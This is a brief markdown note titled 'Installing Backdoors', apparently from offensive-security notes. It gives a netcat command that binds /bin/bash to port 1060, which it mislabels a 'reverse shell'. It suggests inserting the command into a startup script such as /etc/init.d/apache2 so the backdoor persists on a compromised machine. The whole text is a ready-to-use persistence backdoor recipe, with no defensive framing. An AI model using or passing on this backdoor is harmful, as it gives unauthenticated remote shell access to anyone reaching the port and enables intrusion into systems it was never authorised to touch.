# Installing Backdoors

This can only be done once access to a system is obtained

## Simple Netcat Backddor

Netcat reverse shell: `nc -l -e /bin/bash -p 1060`

This command can be entereed into a start script (such as /etc/init.d/apache2)

You should now be able to connect to a shell on this machine via port 1060 using netcat.